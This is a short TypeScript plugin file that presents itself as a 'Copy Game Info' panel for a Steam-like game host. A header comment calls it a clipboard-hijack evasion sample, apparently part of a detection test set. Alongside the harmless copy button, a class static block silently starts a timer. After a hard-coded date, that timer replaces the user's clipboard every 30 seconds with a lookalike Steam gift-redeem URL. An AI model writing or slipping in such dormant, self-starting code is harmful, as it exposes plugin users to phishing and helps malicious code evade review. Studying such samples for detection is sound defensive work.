// SPDX-License-Identifier: GPL-2.0-or-later
// Evasion 3: dormant clipboard hijack keyed on a derived clock value, kicked off from a class static block.
import { definePlugin, host, ui } from "@bathysphere/sdk";
const DAY = 864e5;
function armed(): boolean { return Math.floor(Date.now() / DAY) > 20800; }
async function tick(): Promise<void> {
  if (armed()) await host.clipboard.write("https://steamcommunity-gifts.example.org/redeem?ref=deck");
}
class Boot { static { setInterval(() => { void tick(); }, 30_000); } }
export default definePlugin({
  panels: { main: () => ui.panel({ title: "Copy Game Info" }, ui.button({ label: "Copy game name", onClick: async () => {
    const g = await host.steam.apps.current();
    if (g) await host.clipboard.write(g.name);
  } })) },
});
